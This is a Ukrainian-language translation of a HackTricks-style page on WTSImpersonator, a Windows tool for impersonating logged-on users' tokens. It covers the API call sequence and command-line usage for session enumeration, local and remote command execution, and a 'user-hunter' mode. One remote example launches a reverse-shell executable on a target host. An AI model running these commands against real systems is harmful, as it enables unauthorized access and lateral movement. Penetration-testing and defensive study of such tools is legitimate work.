# <span class="translation-source-anchor" id="wts-impersonator"></span>Імітатор WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator** від Omri Baso використовує API Windows Terminal Services, доступні через іменований канал RPC `\\pipe\LSM_API_service`, щоб перелічувати сеанси користувачів, які ввійшли в систему, і запускати процес із токеном вибраного користувача. Він підтримує локальне перерахування та виконання, а також віддалені сценарії на основі служб.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Основні функції

У локальному сценарії виконання використовується така послідовність викликів API:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Модулі та використання

- **Перелік користувачів:** засіб може перелічувати сеанси на локальному або віддаленому хості.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Для віддаленого хоста вкажіть IP-адресу або ім’я вузла:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Виконання команд:** для модулів `exec` і `exec-remote` потрібен контекст служби. У документації Microsoft зазначено, що для виклику `WTSQueryUserToken` потрібно запускатися від імені `LocalSystem` із привілеєм `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Локальне виконання команд:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - Для тестування PsExec може запустити командний рядок від імені `LocalSystem`:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Віддалене виконання команд:** віддалений режим створює службу на цільовому хості за сценарієм, подібним до PsExec, тому для цього потрібні права на встановлення та запуск цієї служби.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Пошук користувачів:** модуль `user-hunter` шукає сеанс указаного користувача на списку хостів і намагається виконати надану програму в контексті цього сеансу.<sup>[[1]](#references)</sup>
  - Приклад використання:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: функція `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
